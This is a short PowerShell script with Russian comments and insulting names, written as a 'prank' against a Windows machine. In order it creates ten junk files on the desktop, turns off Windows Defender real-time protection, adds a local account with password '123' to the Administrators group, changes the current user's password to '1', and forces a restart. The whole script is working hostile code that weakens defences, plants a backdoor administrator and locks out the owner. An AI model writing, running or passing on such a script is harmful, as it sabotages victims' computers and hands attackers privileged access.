# ЛОХ скрипт
Start-Sleep -Seconds 2

# 1. Создать 10 файлов "ЛОХ"
1..10 | ForEach-Object { New-Item -Path "$env:USERPROFILE\Desktop\ЛОХ$_.txt" -ItemType File -Force }

Start-Sleep -Seconds 2

# 2. Отключить антивирус (Windows Defender)
Set-MpPreference -DisableRealtimeMonitoring $true

Start-Sleep -Seconds 2

# 3. Создать пользователя "ЖОПА МИРА"
$user = "ЖОПА МИРА"
$pass = ConvertTo-SecureString "123" -AsPlainText -Force
New-LocalUser -Name $user -Password $pass -FullName "ЖОПА МИРА" -Description "lol"
Add-LocalGroupMember -Group "Administrators" -Member $user

Start-Sleep -Seconds 2

# 4. Поставить пароль "1" на основного пользователя (текущего)
$currentUser = [Environment]::UserName
net user $currentUser "1"

Start-Sleep -Seconds 2

# 5. Перезагрузить ПК
Restart-Computer -Force
